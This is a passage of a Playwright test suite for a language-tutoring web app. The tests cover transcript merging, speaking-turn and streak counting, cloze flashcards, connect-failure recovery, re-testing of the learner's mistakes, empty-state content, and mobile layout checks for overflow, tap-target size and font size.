      const r = await acc.page.evaluate(() => {
        const j = window.joinTranscriptionFragments;
        return { jp: j(['そう', 'そう']), en: j(['no', ' no']), cumStill: j(['Je', 'Je vou', 'Je voudrais']) };
      });
      eq(r.jp, 'そうそう', 'repeated CJK token swallowed (cumulative branch hit on equal frames)');
      eq(r.en, 'no no', 'repeated word swallowed');
      eq(r.cumStill, 'Je voudrais', 'strictly-longer cumulative partials still collapse correctly');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Stress (c-pair) — ux streak × delta transcript shape (turn counting)');
    await test('8 interleaved spoken turns → computeStudentSpeech counts 8 (not fragments)', async () => {
      await acc.page.reload({ waitUntil: 'load' });          // reset the global transcripts[]
      await acc.page.waitForTimeout(400);
      const r = await acc.page.evaluate(() => {
        // Each user turn arrives as several incremental ASR fragments (delta merges
        // them into ONE transcripts record); a tutor turn separates each. ux's
        // computeStudentSpeech must report 8 spoken turns, not ~24 fragments.
        for (let t = 0; t < 8; t++) {
          window.addTranscript('user', ' I', 'George');
          window.addTranscript('user', ' think', 'George');
          window.addTranscript('user', ' so' + t, 'George');
          window.addTranscript('tutor', 'Muy bien.', 'Lorenzo');
        }
        return window.computeStudentSpeech();
      });
      eq(r.turns, 8, 'spoken-turn count wrong under delta 1-record-per-turn shape');
    });

    await test('a single contiguous utterance counts as 1 turn', async () => {
      await acc.page.reload({ waitUntil: 'load' });
      await acc.page.waitForTimeout(400);
      const turns = await acc.page.evaluate(() => {
        window.addTranscript('user', 'hola', 'George');
        window.addTranscript('user', ' que tal', 'George');
        return window.computeStudentSpeech().turns;
      });
      eq(turns, 1, 'one contiguous utterance should be one turn');
    });

    await test('spoken-seconds capture a turn\'s real span, not 0 (speech2 / redteam #3)', async () => {
      // Merged fragments collapsed a turn to a single timestamp → 0 duration → spoken
      // minutes undercounted. Records now carry endTime; computeStudentSpeech spans
      // time→endTime. Deliver one turn's two fragments ~3.2s apart and require the span
      // to register above the 2s floor (a collapsed/0-span turn would read exactly 2).
      await acc.page.reload({ waitUntil: 'load' });
      await acc.page.waitForTimeout(400);
      await acc.page.evaluate(() => window.addTranscript('user', 'cuéntame', 'George'));
      await acc.page.waitForTimeout(3200);
      const seconds = await acc.page.evaluate(() => {
        window.addTranscript('user', ' una historia larga', 'George'); // same turn, ~3.2s later
        window.addTranscript('tutor', 'Claro.', 'Lorenzo');            // close the run
        return window.computeStudentSpeech().seconds;
      });
      assert(seconds >= 3, `turn span undercounted: got ${seconds}s (floor is 2s; span should be ~3s)`);
    });

    await test('streak credits a day at ≥8 spoken turns, not below', async () => {
      const r = await acc.page.evaluate(() => {
        const today = new Date().toISOString();
        const day = today.slice(0, 10);
        // qualifying day: 8 turns
        localStorage.setItem('watson_sessions', JSON.stringify([
          { language: 'spanish', date: today, duration_seconds: 600, student_turns: 8, student_seconds: 200 }
        ]));
        const qualifies = window.getSessionStats().streak;
        // below floor: 2 turns / 30s, non-legacy (has speech fields) → no credit
        localStorage.setItem('watson_sessions', JSON.stringify([
          { language: 'spanish', date: today, duration_seconds: 600, student_turns: 2, student_seconds: 30 }
        ]));
        const belowFloor = window.getSessionStats().streak;
        return { qualifies, belowFloor };
      });
      assert(r.qualifies >= 1, 'a real-talk day (8 turns) did not earn streak credit');
      eq(r.belowFloor, 0, 'a below-floor day (2 turns) wrongly earned streak credit');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Stress (d) — misc: new-user Evidence Board + analysis cadence with/without key');
    await test('brand-new user sees all 12 Evidence tiles, every one locked', async () => {
      const r = await acc.page.evaluate(() => {
        localStorage.removeItem('watson_sessions');
        if (typeof window.renderEvidenceBoard !== 'function') throw new Error('renderEvidenceBoard missing');
        const html = window.renderEvidenceBoard();
        const total = (html.match(/evidence-card /g) || []).length;
        const unlocked = (html.match(/evidence-card unlocked/g) || []).length;
        return { total, unlocked };
      });
      eq(r.total, 12, 'Evidence Board should render exactly 12 tiles for a new user');
      eq(r.unlocked, 0, 'a brand-new user should have 0 unlocked tiles');
    });

    await test('analysis cadence counts sessions with AND without an API key (no throw)', async () => {
      const r = await acc.page.evaluate(() => {
        localStorage.removeItem('watson_learning_profile');
        // without key: must count but never call (or throw)
        localStorage.removeItem('watson_api_key');
        for (let i = 0; i < 7; i++) window.advanceAnalysisCadence('spanish');
        const noKey = window.getLearningProfile().spanish.sessionsCompleted;
        // with key: stub the analysis calls so we don't fire a real fetch at the %7 boundary
        let weeklyFired = 0;
        window.runWeeklyAnalysis = async () => { weeklyFired++; };
        window.runMonthlyAnalysis = async () => {};
        localStorage.setItem('watson_api_key', 'test');
        window.advanceAnalysisCadence('spanish');            // 8th
        window.advanceAnalysisCadence('spanish');            // 9th
        const withKey = window.getLearningProfile().spanish.sessionsCompleted;
        return { noKey, withKey, weeklyFired };
      });
      eq(r.noKey, 7, 'cadence did not count sessions without an API key');
      eq(r.withKey, 9, 'cadence stopped counting once a key was present');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Stress (e) — cloze productive recall (bravo) + recognition fallback');
    await test('buildCloze blanks the target in a sentence, returns null when absent', async () => {
      const r = await acc.page.evaluate(() => {
        if (typeof window.buildCloze !== 'function') throw new Error('buildCloze missing');
        const hit = window.buildCloze('La araña teje su red en el jardín.', 'la araña');
        const miss = window.buildCloze('Una frase sin la palabra.', 'xyzzy');
        return { hit, miss };
      });
      assert(r.hit && /———/.test(r.hit.cloze), `cloze did not blank the target: ${JSON.stringify(r.hit)}`);
      assert(!/araña/.test(r.hit.cloze), 'the answer word leaked into the cloze front');
      assert(r.hit.answer, 'cloze has no answer');
      eq(r.miss, null, 'a word not present should yield null (→ recognition fallback)');
    });

    await test('an A2+ vocab card WITH context renders a cloze blank; reveal shows word + sentence + TTS', async () => {
      const r = await acc.page.evaluate(() => {
        // srsgate gates production by level — cloze only kicks in at A2+ (local↑).
        localStorage.setItem('watson_learning_profile', JSON.stringify({ spanish: { currentLevel: 'resident', currentUnit: 0 } }));
        localStorage.setItem('watson_srs_cards', JSON.stringify([
          { word: 'araña', meaning: 'spider', lang: 'spanish', context: 'La araña teje su red.',
            stability: 2, difficulty: 5, due: '2020-01-01', reps: 1, lapses: 0 }
        ]));
        window.showSrsReview();
        const front = document.getElementById('srsBody').innerHTML;
        if (typeof window.srsShowAnswer === 'function') window.srsShowAnswer();
        const afterReveal = document.getElementById('srsBody').innerHTML;
        return { front, afterReveal };
      });
      assert(/———/.test(r.front), 'cloze blank not shown on the card front');
      assert(/Fill the blank/i.test(r.front), 'cloze front is not prompting production');
      assert(/araña/.test(r.afterReveal), 'reveal did not show the answer word');
      assert(/La araña teje su red/.test(r.afterReveal), 'reveal did not show the full context sentence');
      assert(/Play pronunciation|speakWord\(/.test(r.afterReveal), 'reveal has no TTS speaker button');
    });

    await test('a bare vocab card (no context) falls back to recognition direction', async () => {
      const front = await acc.page.evaluate(() => {
        localStorage.setItem('watson_learning_profile', JSON.stringify({ spanish: { currentLevel: 'resident', currentUnit: 0 } }));
        localStorage.setItem('watson_srs_cards', JSON.stringify([
          { word: 'gato', meaning: 'cat', lang: 'spanish',
            stability: 2, difficulty: 5, due: '2020-01-01', reps: 1, lapses: 0 }
        ]));
        window.showSrsReview();
        return document.getElementById('srsBody').innerHTML;
      });
      assert(/gato/.test(front) && !/———/.test(front),
        'bare vocab (no context) should not produce a cloze blank');
    });

    await test('srsgate: A1 beginner reviews in recognition; A2+ flips to production/cloze (same card)', async () => {
      const r = await acc.page.evaluate(() => {
        const card = { word: 'araña', meaning: 'spider', lang: 'spanish', context: 'La araña teje su red.',
          stability: 2, difficulty: 5, due: '2020-01-01', reps: 1, lapses: 0 };
        const frontAt = (level) => {
          localStorage.setItem('watson_learning_profile', JSON.stringify({ spanish: { currentLevel: level, currentUnit: 0 } }));
          localStorage.setItem('watson_srs_cards', JSON.stringify([card]));
          window.showSrsReview();
          return document.getElementById('srsBody').innerHTML;
        };
        return { a1: frontAt('newcomer'), a2: frontAt('local') };
      });
      // A1: recognition — shows the word itself, no cloze blank
      assert(/araña/.test(r.a1) && !/———/.test(r.a1), 'A1 beginner should review in recognition (word shown, no blank)');
      // A2+: production — the word is hidden behind a cloze blank
      assert(/———/.test(r.a2), 'A2+ should flip to a cloze production prompt');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Stress (f) — connect-failure recovery (delta) + self-correction prompt');
    await test('recoverFromFailedConnect returns to the ready screen with a Try-again toast (not blank)', async () => {
      const r = await acc.page.evaluate(() => {
        if (typeof window.recoverFromFailedConnect !== 'function') throw new Error('recoverFromFailedConnect missing');
        // simulate a session that never opened
        document.getElementById('sessionScreen').classList.add('active');
        document.getElementById('readyScreen').classList.remove('active');
        window.recoverFromFailedConnect();
        const ready = document.getElementById('readyScreen').classList.contains('active');
        const session = document.getElementById('sessionScreen').classList.contains('active');
        const toast = document.getElementById('toastHost');
        const tryAgain = toast ? /try again/i.test(toast.textContent) : false;
        // "blank-dead" = no screen active at all
        const anyActive = !!document.querySelector('.ready-screen.active, .review-screen.active, #reviewCardsScreen.active, .progress-screen.active, #sessionScreen.active, #setupScreen');
        return { ready, session, tryAgain, anyActive };
      });
      assert(r.ready, 'recovery did not re-activate the ready screen');
      assert(!r.session, 'recovery left the (dead) session screen active');
      assert(r.tryAgain, 'no "Try again" retry toast was shown');
      assert(r.anyActive, 'blank-dead page: no screen is active after recovery');
    });

    await test('connect-failure handlers are wired to recovery, and retry re-invokes startSession (source)', () => {
      const src = readFileSync(resolve(REPO, 'index.html'), 'utf8');
      // ws error/close before open → recoverFromFailedConnect, guarded by !sessionActive
      assert(/recoverFromFailedConnect\(\)/.test(src), 'recoverFromFailedConnect is never called');
      assert(/onClick:\s*\(\)\s*=>\s*startSession\(\)/.test(src), 'the Try-again retry is not wired to startSession');
      assert(/!sessionActive[\s\S]{0,160}recoverFromFailedConnect/.test(src),
        'recovery is not guarded by the never-opened (!sessionActive) condition');
    });

    await test('CF lane: lesson prompt elicits self-correction on high-value errors (not just recasts)', async () => {
      const prompt = await acc.page.evaluate(() => {
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }]));
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(/high-value/i.test(prompt), 'prompt does not single out high-value errors');
      assert(/NUDGE|try saying it again|fix it themselves/i.test(prompt),
        'prompt does not elicit learner self-correction');
    });

    // ──────────────────────────────────────────────────────────────────────
    group('Stress (g) — loop-close (alpha): error cards re-tested in the next conversation');
    await test('a freshly-minted error card reaches the NEXT lesson prompt (the closed loop)', async () => {
      const prompt = await acc.page.evaluate(() => {
        const nowIso = new Date().toISOString();
        // exactly what generateErrorCardsFromReview mints: lapses 0, low stability ~3.17,
        // source 'error', due today — matches NEITHER struggled(lapses>0) NOR mastered(stab>10).
        localStorage.setItem('watson_srs_cards', JSON.stringify([
          { word: 'la araña', correct: 'la araña', said: 'el araña', why: 'araña is feminine',
            meaning: 'araña is feminine', lang: 'spanish', source: 'error', cardMode: 'produce',
            stability: 3.17, difficulty: 5, due: new Date().toISOString().slice(0, 10),
            reps: 0, lapses: 0, created: nowIso }
        ]));
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }]));
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(/MISTAKES TO RE-TEST/i.test(prompt), 'error cards never reach the conversation prompt');
      assert(/la araña/.test(prompt), 'the correct form to re-elicit is missing');
      assert(/el araña/.test(prompt), 'the student\'s own wrong form is not surfaced for context');
      // the bug it closes: a lapses:0 error card must NOT be (mis)counted as a struggled word
      assert(!/STRUGGLES WITH[^\n]*araña/i.test(prompt),
        'error card leaked into the struggled-words list (lapses:0 should exclude it there)');
    });

    await test('re-test list is bounded: stale + not-due error cards are excluded', async () => {
      const prompt = await acc.page.evaluate(() => {
        const old = new Date(Date.now() - 10 * 24 * 60 * 60 * 1000).toISOString(); // 10 days ago
        const future = new Date(Date.now() + 30 * 24 * 60 * 60 * 1000).toISOString().slice(0, 10);
        localStorage.setItem('watson_srs_cards', JSON.stringify([
          { word: 'staleform', correct: 'staleform', said: 'x', why: 'old', lang: 'spanish',
            source: 'error', stability: 3.17, difficulty: 5, due: future, reps: 0, lapses: 0, created: old }
        ]));
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }]));
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(!/staleform/.test(prompt), 'a stale (>7d) and not-due error card should not be re-tested');
    });

    await test('re-test list is capped (newest kept, oldest dropped)', async () => {
      const prompt = await acc.page.evaluate(() => {
        const cards = [];
        for (let i = 0; i < 10; i++) {
          cards.push({ word: 'corr' + i, correct: 'corr' + i, said: 's' + i, why: 'w', lang: 'spanish',
            source: 'error', stability: 3.17, difficulty: 5, due: new Date().toISOString().slice(0, 10),
            reps: 0, lapses: 0, created: new Date(Date.now() - i * 60000).toISOString() }); // corr0 newest
        }
        localStorage.setItem('watson_srs_cards', JSON.stringify(cards));
        localStorage.setItem('watson_sessions', JSON.stringify([{ language: 'spanish' }]));
        return window.buildLessonPrompt('spanish', { name: 'George' });
      });
      assert(/corr0/.test(prompt), 'newest error card missing from the (capped) re-test list');
      assert(!/corr9\b/.test(prompt), 'cap not enforced — the oldest of 10 leaked into the re-test list');
    });

    // ════════════════════════════════════════════════════════════════════════
    // FUNCTIONAL CONTENT — the geometry gate (overflow/tap/font) passes a polished
    // rectangle with NOTHING in it. These assert each surface actually RENDERS —
    // real content when seeded, a non-blank empty-state message when fresh — in BOTH
    // states. Fail if a content container is whitespace-only. (Caught: the Cards tab
    // rendering blank because showSrsReview() early-returns when no cards are due.)
    group('Functional content — Case Board / Review Cards / Stats render (empty + seeded)');
    const FUNC_EMPTY = () => {
      localStorage.setItem('watson_native_lang', 'en');
      localStorage.setItem('watson_selected_langs', JSON.stringify(['es']));
    };
    const FUNC_SEEDED = () => {
      localStorage.setItem('watson_native_lang', 'en');
      localStorage.setItem('watson_selected_langs', JSON.stringify(['es']));
      const today = new Date().toISOString();
      localStorage.setItem('watson_sessions', JSON.stringify([
        { language: 'spanish', date: today, duration_seconds: 600, student_turns: 8, student_seconds: 200 }
      ]));
      localStorage.setItem('watson_srs_cards', JSON.stringify([
        { word: 'hola', lang: 'spanish', meaning: 'hello', context: 'Hola amigo.', source: 'session',
          stability: 2, difficulty: 5, due: '2020-01-01', reps: 0, lapses: 0 },
        { word: 'la araña', correct: 'la araña', said: 'el araña', why: 'feminine', meaning: 'feminine',
          lang: 'spanish', source: 'error', cardMode: 'produce', stability: 3, difficulty: 5,
          due: '2020-01-01', reps: 0, lapses: 0 }
      ]));
      localStorage.setItem('watson_learning_profile', JSON.stringify({
        spanish: { currentLevel: 'resident', currentUnit: 0, weaknesses: [], strengths: [], gapHistory: [], errorTrend: [], sessionsAnalyzed: 1 }
      }));
    };
    // For each surface capture, per container: trimmed text + whether it carries a
    // CTA (an actionable button/link within it). POLISH-RUBRIC P0: an empty panel must
    // never be blank — it must show STATUS + REASON + ONE clear CTA. So the empty-state
    // bar is not just "non-whitespace" but "a real message (≥15 chars) AND a CTA".
    async function functionalSnapshot(seed) {
      const context = await browser.newContext();
      await context.addInitScript(seed);
      const page = await context.newPage();
      await page.goto(BASE(port), { waitUntil: 'load' });
      await page.waitForTimeout(800);
      const snap = await page.evaluate(() => {
        const probe = id => {
          const el = document.getElementById(id);
          if (!el) return { text: '(missing)', cta: false };
          const text = el.textContent.replace(/\s+/g, ' ').trim();
          const cta = !!el.querySelector('button, a[href], [onclick], input[type="button"], input[type="submit"]');
          return { text, cta };
        };
        const caseBoard = probe('caseBoardContent');               // rendered on home load
        if (window.switchTab) window.switchTab('cards');           // → review cards view
        const srsBody = probe('srsBody');
        if (window.switchTab) window.switchTab('stats');           // → progress/stats
        const progressBody = probe('progressBody');
        return { caseBoard, srsBody, progressBody };
      });
      await context.close();
      return snap;
    }
    const fnEmpty = await functionalSnapshot(FUNC_EMPTY);
    const fnSeed = await functionalSnapshot(FUNC_SEEDED);
    // Empty-state acceptance: a real status/reason message AND an actionable CTA.
    const okEmptyState = (c) => c.text.length >= 15 && c.cta;

    await test('Case Board: empty = status+reason+CTA (not a void); seeded = real cases', () => {
      assert(fnEmpty.caseBoard.text.length > 0, 'Case Board empty state is whitespace-only (a blank void)');
      assert(okEmptyState(fnEmpty.caseBoard),
        `Case Board empty state lacks a message+CTA (POLISH P0): text="${fnEmpty.caseBoard.text.slice(0, 50)}" hasCTA=${fnEmpty.caseBoard.cta}`);
      assert(fnSeed.caseBoard.text.length > 0 && !/^no cases yet/i.test(fnSeed.caseBoard.text),
        `seeded Case Board still shows the empty-state: "${fnSeed.caseBoard.text.slice(0, 40)}"`);
    });

    await test('Review Cards: empty = status+reason+CTA (not a blank/dead 0-state); seeded = a card', () => {
      assert(fnEmpty.srsBody.text.length > 0,
        'Review Cards view is WHITESPACE-ONLY in the empty state — a polished rectangle with no content (showSrsReview early-returns with no empty-state)');
      assert(okEmptyState(fnEmpty.srsBody),
        `Review Cards 0-state lacks a message+CTA (POLISH P0): text="${fnEmpty.srsBody.text.slice(0, 50)}" hasCTA=${fnEmpty.srsBody.cta}`);
      assert(fnSeed.srsBody.text.length > 0 && /araña|hola|spanish/i.test(fnSeed.srsBody.text),
        `seeded Review Cards did not render a card: "${fnSeed.srsBody.text.slice(0, 40)}"`);
    });

    await test('Stats/Progress: empty = status+reason+CTA (not a void); seeded = real stats', () => {
      assert(fnEmpty.progressBody.text.length > 0, 'Stats empty state is whitespace-only (a blank void)');
      assert(okEmptyState(fnEmpty.progressBody),
        `Stats empty state lacks a message+CTA (POLISH P0): text="${fnEmpty.progressBody.text.slice(0, 50)}" hasCTA=${fnEmpty.progressBody.cta}`);
      assert(fnSeed.progressBody.text.length > 0 && /session|streak|minute/i.test(fnSeed.progressBody.text),
        `seeded Stats did not render real stats: "${fnSeed.progressBody.text.slice(0, 40)}"`);
    });

    // Multi-language learner: the Case Board must represent EVERY active language, not
    // silently drop one. (bravo's visual-QA find: focus areas were collected spanish-
    // first then slice(0,4) → an es+ja learner saw 4 spanish, ZERO japanese. Round-robin
    // fix.) Generalizes that into a machine check so a dropped language can't ship again.
    await test('Case Board represents every active language (es+ja both present)', async () => {
      const txt = await acc.page.evaluate(() => {
        const today = new Date().toISOString();
        localStorage.setItem('watson_native_lang', 'en');
        localStorage.setItem('watson_selected_langs', JSON.stringify(['es', 'ja']));
        localStorage.setItem('watson_sessions', JSON.stringify([
          { language: 'spanish', date: today, duration_seconds: 600, student_turns: 8, student_seconds: 200 },
          { language: 'japanese', date: today, duration_seconds: 600, student_turns: 8, student_seconds: 200 },
        ]));
        if (window.rebuildHomeScreen) window.rebuildHomeScreen();
        if (window.refreshHomeScreen) window.refreshHomeScreen();
        else if (window.updateCaseBoard) window.updateCaseBoard();
        const el = document.getElementById('caseBoardContent');
        return el ? el.textContent : '';
      });
      assert(/🇪🇸/.test(txt), `Spanish focus areas missing from the Case Board: "${txt.slice(0, 60)}"`);
      assert(/🇯🇵/.test(txt),
        `Japanese focus areas missing — a learner's language was silently dropped from the Case Board (slice-first-lang bug): "${txt.slice(0, 80)}"`);
    });

    // ════════════════════════════════════════════════════════════════════════
    // MOBILE VIEWPORT (390×844, iPhone-12-class). Per major screen assert:
    //   (a) no horizontal overflow  (b) every visible tap target ≥44px
    //   (c) 0 console / page errors
    // (a)+(c) already pass on master (prior ux work) → immediate regression guards.
    // (b) is the mobile lanes' work — RED until tutor-mobile-{session,review,debrief}
    // land — so the suite count grows and any future mobile regression is caught.
    group('Mobile viewport (390×844) — overflow / tap targets / errors');
    const MOBILE = { width: 390, height: 844 };
    const seedMobileHome = () => {
      localStorage.setItem('watson_native_lang', 'en');
      localStorage.setItem('watson_selected_langs', JSON.stringify(['es', 'ja']));
      localStorage.setItem('watson_learning_profile', JSON.stringify({ spanish: { currentLevel: 'resident', currentUnit: 0 } }));
      localStorage.setItem('watson_srs_cards', JSON.stringify([
        { word: 'hola', lang: 'spanish', meaning: 'hello', context: 'Hola, ¿qué tal amigo?',
          stability: 2, difficulty: 5, due: '2020-01-01', reps: 1, lapses: 0 }
      ]));
    };
    // DOCUMENTED font-size whitelist — the ONLY visible text allowed below 12px.
    // Anything else <12px fails the per-screen font scan (this list is the ENTIRE
    // whitelist; every entry must be justified, else the fix is to bump the text).
    //
    // - tab-bar label/badge (the iOS-convention ~10pt candidate) is NOT here: delta
    //   BUMPED them to 12px rather than exempt, so they pass on their own merits.
    // - The only exemptions are the decorative dimmed (opacity 0.4/0.5) keyboard-
    //   shortcut affordances inside the SRS review buttons — the "(space)" reveal hint
    //   and the "1/2/3/4" rating digits. They are de-emphasised chrome, not content
    //   (redteam did not flag them; the matching content — .rating-days — is ≥12px).
    const FONT_EXEMPT = [
      '.srs-show-btn span[style*="opacity"]',     // "(space)" reveal hint, opacity 0.4
      '.srs-rating-btn span[style*="opacity"]',   // "1/2/3/4" rating digits, opacity 0.5
    ].join(', ');
    // In-page measurement: (1) horizontal overflow, (2) sub-44px visible tap targets
    // (logo + WCAG-2.5.5 inline text links exempted), (3) EXHAUSTIVE — every visible
    // text node whose computed font-size is <12px and isn't in FONT_EXEMPT.
    const MOBILE_MEASURE = (exemptSel) => {
      const overflow = document.documentElement.scrollWidth - window.innerWidth;
      const tapSel = 'button, [role="button"], a[href], .onboard-item, .tab-bar-item, .mode-switch, select';
      const violators = [];
      for (const el of document.querySelectorAll(tapSel)) {
        if (el.classList.contains('logo') || el.closest('.logo')) continue;
        if (el.tagName === 'A' && getComputedStyle(el).display === 'inline') continue;
        if (el.offsetParent === null && getComputedStyle(el).position !== 'fixed') continue;
        const r = el.getBoundingClientRect();
        if (r.width === 0 || r.height === 0) continue;
        if (r.width < 44 || r.height < 44) {
          const id = el.id ? '#' + el.id : '.' + ((el.className && el.className.toString) ? el.className.toString().split(' ')[0] : el.tagName);
          violators.push(`${id} ${Math.round(r.width)}×${Math.round(r.height)}`);
        }
      }
      // Exhaustive visible-text-node font scan.
      const smallFonts = [], seenF = new Set();
      const walker = document.createTreeWalker(document.body, NodeFilter.SHOW_TEXT);
      let node;
      while ((node = walker.nextNode())) {
        const txt = node.textContent.replace(/\s+/g, ' ').trim();
        if (!txt) continue;
        const el = node.parentElement;
        if (!el) continue;
        if (exemptSel && el.closest(exemptSel)) continue;
        const cs = getComputedStyle(el);
        if (cs.display === 'none' || cs.visibility === 'hidden') continue;
        if (el.offsetParent === null && cs.position !== 'fixed') continue;
        const r = el.getBoundingClientRect();
        if (r.width === 0 || r.height === 0) continue;
        const fs = parseFloat(cs.fontSize);
        if (fs < 12) {
          const d = el.tagName.toLowerCase() + (el.id ? '#' + el.id : (el.className && el.className.toString ? '.' + el.className.toString().trim().split(/\s+/)[0] : ''));
          const key = d + '|' + Math.round(fs);
          if (!seenF.has(key)) { seenF.add(key); smallFonts.push(`${Math.round(fs)}px ${d} "${txt.slice(0, 18)}"`); }
        }
      }
      return { overflow, violators, smallFonts };
    };
    async function mobileScreen(prep, { seed = true, viewport = MOBILE } = {}) {
      const context = await browser.newContext({ viewport });
      if (seed) await context.addInitScript(seedMobileHome);
      const page = await context.newPage();
      const cons = [], perr = [];
      page.on('console', m => { if (m.type() === 'error') cons.push(m.text()); });
      page.on('pageerror', e => perr.push(String(e.message || e)));
      await page.goto(BASE(port), { waitUntil: 'load' });
      await page.waitForTimeout(700);
      if (prep) await page.evaluate(prep);
      await page.waitForTimeout(300);
      const m = await page.evaluate(MOBILE_MEASURE, FONT_EXEMPT);
      await context.close();
      return { ...m, cons, perr };
    }
    // Each major screen: a prep snippet that brings it on-screen at 390px. Landing
    // runs UNSEEDED (fresh → onboarding); the rest seed a returning user first.
    const SCREENS = [
      ['landing/onboarding', null, { seed: false }],
      ['home (setup)', null, {}],
      ['settings modal', `openSettings();`, {}],
      ['ready (first-run)', `localStorage.removeItem('watson_api_key');window.selectLang({dataset:{lang:'spanish'}});`, {}],
      ['live session', `document.querySelectorAll('.onboard-screen,.review-screen,#setupScreen,#progressScreen,#reviewCardsScreen').forEach(e=>e.classList&&e.classList.remove('active'));document.getElementById('setupScreen').style.display='none';document.getElementById('sessionScreen').classList.add('active');window.addTranscript&&window.addTranscript('user','hola que tal','George');`, {}],
      ['review cards (SRS)', `window.showSrsReview();`, {}],
      ['session debrief', `document.getElementById('setupScreen').style.display='none';document.getElementById('reviewScreen').classList.add('active');document.getElementById('reviewBody').innerHTML='<h2>Debrief</h2><p>'+'palabra '.repeat(80)+'</p>';`, {}],
      ['progress', `if(window.showProgress)window.showProgress();`, {}],
    ];
    for (const [name, prep, opts] of SCREENS) {
      await test(`mobile ${name}: no horizontal overflow + 0 console/page errors`, async () => {
        const r = await mobileScreen(prep, opts);
        assert(r.overflow <= 1, `horizontal overflow at 390px: ${r.overflow}px (scrollWidth exceeds viewport)`);
        assert(r.cons.length === 0 && r.perr.length === 0,
          `errors at 390px — console: ${JSON.stringify(r.cons)} page: ${JSON.stringify(r.perr)}`);
      });
      await test(`mobile ${name}: all visible tap targets ≥44px`, async () => {
        const r = await mobileScreen(prep, opts);
        assert(r.violators.length === 0, `sub-44px tap targets: ${r.violators.join(', ')}`);
      });
      await test(`mobile ${name}: every visible text ≥12px (exempt: tab-bar label/badge)`, async () => {
        const r = await mobileScreen(prep, opts);
        assert(r.smallFonts.length === 0, `un-exempted text <12px: ${r.smallFonts.join('  |  ')}`);
      });
    }

    // First-run ready screen: with NO stored key the inline "Save Key" button must be
    // in-viewport + actionable (Playwright trial-click verifies visible/stable/hit-
    // testable/enabled, scrolling into view if the screen is scrollable). redteam found
    // it BELOW THE FOLD on a non-scrollable ready screen → unreachable. Three viewports:
    // smallest portrait, landscape, and a keyboard-open short height.
    for (const [w, h, label] of [[320, 568, 'iPhone-SE portrait'], [844, 390, 'landscape'], [390, 400, 'keyboard-open']]) {
      await test(`ready first-run: Save-Key reachable+clickable at ${w}×${h} (${label})`, async () => {
        const context = await browser.newContext({ viewport: { width: w, height: h } });
        await context.addInitScript(seedMobileHome);
        const page = await context.newPage();
        await page.goto(BASE(port), { waitUntil: 'load' });
        await page.waitForTimeout(600);
        await page.evaluate(() => { localStorage.removeItem('watson_api_key'); window.selectLang({ dataset: { lang: 'spanish' } }); });
        await page.waitForTimeout(300);
        const save = page.locator('#apiKeyInline button');
        let visible = false, reachable = true, err = '';
        try {
          visible = await save.isVisible();
          await save.click({ trial: true, timeout: 3500 });   // throws if not actionable/reachable
        } catch (e) { reachable = false; err = String(e.message || e).split('\n')[0]; }
        await context.close();
        assert(visible, 'first-run Save-Key button is not visible on the ready screen');
        assert(reachable, `Save-Key not reachable/clickable at ${w}×${h} — below the fold / not scrollable? (${err})`);
      });
    }

    // Safe-area: the headless gate is BLIND to env() (=0, no notch), so guard the iOS
    // home-indicator fix at SOURCE level — the bottom action bars must pad for the inset.
    // (alpha: the mobile .controls shorthand padding was clobbering the @supports inset;
    //  delta: .review-actions debrief bar.) Catches a flat-padding regression.
    await test('mobile safe-area: bottom bars respect env(safe-area-inset-bottom) (source guard)', () => {
      const src = readFileSync(resolve(REPO, 'index.html'), 'utf8');
      assert(/padding:\s*14px\s+12px\s+calc\(\s*14px\s*\+\s*env\(safe-area-inset-bottom/.test(src),
        'mobile .controls padding no longer folds in env(safe-area-inset-bottom) — mic/end can sit under the home indicator');
      assert(/\.review-actions[\s\S]{0,600}env\(safe-area-inset-bottom/.test(src),
        '.review-actions (debrief bar) lost its safe-area padding');
      assert((src.match(/env\(safe-area-inset-bottom/g) || []).length >= 4,
        'safe-area insets thinned out across the bottom bars');
    });

    // Landscape (844×390): orientation flip must not introduce overflow or shrink the
    // session controls (alpha: base .end/.cheat-btn 42→44, side insets on .transcript/.controls).
    for (const [name, prep] of [
      ['live session', `document.querySelectorAll('.onboard-screen,.review-screen,#setupScreen,#progressScreen,#reviewCardsScreen').forEach(e=>e.classList&&e.classList.remove('active'));document.getElementById('setupScreen').style.display='none';document.getElementById('sessionScreen').classList.add('active');`],
      ['home (setup)', null],
    ]) {
      await test(`landscape ${name} (844×390): no overflow, tap targets ≥44px, 0 errors`, async () => {
        const r = await mobileScreen(prep, { viewport: { width: 844, height: 390 } });
        assert(r.overflow <= 1, `landscape horizontal overflow: ${r.overflow}px`);
        assert(r.cons.length === 0 && r.perr.length === 0, `landscape errors: ${JSON.stringify(r.cons)} ${JSON.stringify(r.perr)}`);
        assert(r.violators.length === 0, `landscape sub-44px tap targets: ${r.violators.join(', ')}`);
      });
    }

    // ════════════════════════════════════════════════════════════════════════
    // Onboarding completion must hand a brand-new MOBILE user the bottom nav.
    // finishOnboarding() lands on the home screen but used to skip showTabBar(), so
    // the tab bar was missing until the NEXT reload — a first-run home with no nav
    // reads broken. NEGATIVE CONTROL: this FAILS on the pre-fix build (post-onboard
    // #tabBar is display:none) and PASSES once finishOnboarding() calls showTabBar()
    // (CSS still gates it to ≤900px, so desktop stays bar-free). Also re-checks that
    // the :has() onboarding chrome gate RELEASES on completion.
    group('Onboarding completion — mobile nav appears without reload (delta fix)');
    await test('finishOnboarding shows the bottom tab bar at 390px (no reload) + releases the chrome gate', async () => {
      const context = await browser.newContext({ viewport: MOBILE });   // unseeded → fresh onboarding
      const page = await context.newPage();
      await page.goto(BASE(port), { waitUntil: 'load' });
      await page.waitForTimeout(600);
      // During onboarding: native picker is active AND the header chrome is gated OFF.
      const start = await page.evaluate(() => ({
        nativeActive: document.getElementById('onboardNative').classList.contains('active'),
        chromeHidden: getComputedStyle(document.querySelector('.header-right')).display === 'none',
        tabHidden: getComputedStyle(document.getElementById('tabBar')).display === 'none',
      }));
      assert(start.nativeActive, 'fresh load did not open the native-language onboarding screen');
      assert(start.chromeHidden, 'header chrome was NOT gated off during onboarding (:has gate broken)');
